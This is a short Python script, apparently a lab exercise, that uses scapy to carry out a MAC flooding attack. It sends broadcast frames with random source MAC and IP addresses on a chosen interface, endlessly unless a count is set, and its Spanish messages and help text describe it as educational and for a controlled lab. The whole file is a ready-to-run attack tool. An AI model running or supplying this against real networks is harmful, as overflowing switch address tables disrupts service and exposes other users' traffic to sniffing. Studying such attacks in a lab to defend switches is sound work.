#!/usr/bin/env python3

from scapy.all import Ether, IP, UDP, RandMAC, RandIP, sendp
import argparse
import time

def mac_flood(interface, count, delay):
    print(f"[+] Iniciando MAC Flooding en interfaz: {interface}")
    print(f"[+] Paquetes a enviar: {count}")
    print("[+] Presione CTRL+C para detener.\n")

    sent = 0

    try:
        while count == 0 or sent < count:
            packet = (
                Ether(src=RandMAC(), dst="ff:ff:ff:ff:ff:ff") /
                IP(src=RandIP(), dst="255.255.255.255") /
                UDP(sport=12345, dport=80)
            )

            sendp(packet, iface=interface, verbose=False)
            sent += 1

            print(f"[+] Paquete enviado #{sent}")

            if delay > 0:
                time.sleep(delay)

    except KeyboardInterrupt:
        print("\n[!] Ataque detenido por el usuario.")

    print(f"\n[+] Total de paquetes enviados: {sent}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Script educativo para ataque MAC Flooding en laboratorio controlado"
    )

    parser.add_argument("-i", "--interface", required=True, help="Interfaz de red, ejemplo: eth0")
    parser.add_argument("-c", "--count", type=int, default=0, help="Cantidad de paquetes. 0 = infinito")
    parser.add_argument("-d", "--delay", type=float, default=0, help="Retardo entre paquetes")

    args = parser.parse_args()

    mac_flood(args.interface, args.count, args.delay)
